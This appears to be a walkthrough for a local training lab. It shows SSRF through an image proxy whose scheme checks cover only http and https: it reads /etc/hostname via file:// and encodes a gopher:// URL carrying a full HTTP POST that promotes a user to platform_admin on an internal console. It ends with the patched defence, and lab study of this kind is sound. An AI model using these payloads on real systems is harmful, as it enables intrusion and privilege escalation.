# SCH-03 · gopher writes a POST

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

## 1. See the feature work

1. Sign in as `maya.chen` and add the link `http://www.northwind-news.example/articles/freight-outlook-2027`
   (**Links → Add link**). Its page has a *Preview image* card that loads the article's image through NexaLink:
   `/media/proxy?url=http://cdn.brightpixel.example/img/northwind-freight-outlook-2027.png`.
2. Open `http://127.0.0.1:9080/media/proxy?url=http://admin.nexalink.internal/` → *The image proxy does not fetch
   from that address.* The http checks are correct: the name is resolved and the address refused.

## 2. Other schemes are not checked

`/media/proxy?url=file:///etc/hostname` answers with the container's host name: the checks only run for `http` and
`https`, and libcurl speaks every protocol it was built with, including `gopher`.

A gopher URL `gopher://host:port/_<bytes>` connects to host:port and sends the percent-decoded bytes after the `_`,
so it can carry a complete HTTP request.

## 3. Promote jonas.weber on the Ops Console

The Ops Console (`admin.nexalink.internal`, port 80) has a JSON API: `POST /api/v1/accounts/<user>/role` with
`Content-Type: application/json`, `X-Requested-By: ops-console` and a body such as `{"role": "platform_admin"}`.
The request to send:

```
POST /api/v1/accounts/jonas.weber/role HTTP/1.1
Host: admin.nexalink.internal
Content-Type: application/json
X-Requested-By: ops-console
Content-Length: 26
Connection: close

{"role": "platform_admin"}
```

Percent-encode it (every CR LF becomes `%0D%0A`, spaces `%20`) after `gopher://admin.nexalink.internal:80/_`, then
percent-encode the whole URL once more for the `url` parameter:

```
GET /media/proxy?url=gopher%3A%2F%2Fadmin.nexalink.internal%3A80%2F_POST%2520%252Fapi%252Fv1%252Faccounts%252Fjonas.weber%252Frole%2520HTTP%252F1.1%250D%250AHost%253A%2520admin.nexalink.internal%250D%250A…
```

The proxy relays the Ops Console's answer (`{"ok": true, "account": {…"role": "platform_admin"…}}`), and the
dashboard marks the lab solved when the Ops Console records `account.role_changed` for `jonas.weber`.
In Python: `"gopher://admin.nexalink.internal:80/_" + urllib.parse.quote(request, safe="")`, then quote the result again
for the query string.

## 4. What the patched build does

In the patched build the same URL gets *We couldn't fetch that URL.* (HTTP 502). `SafeFetch` sets
`CURLOPT_PROTOCOLS_STR` and `CURLOPT_REDIR_PROTOCOLS_STR` to `http,https`, its parser refuses any other scheme, and
only image types are relayed. The dashboard shows the attempt as **blocked**; preview images still load.
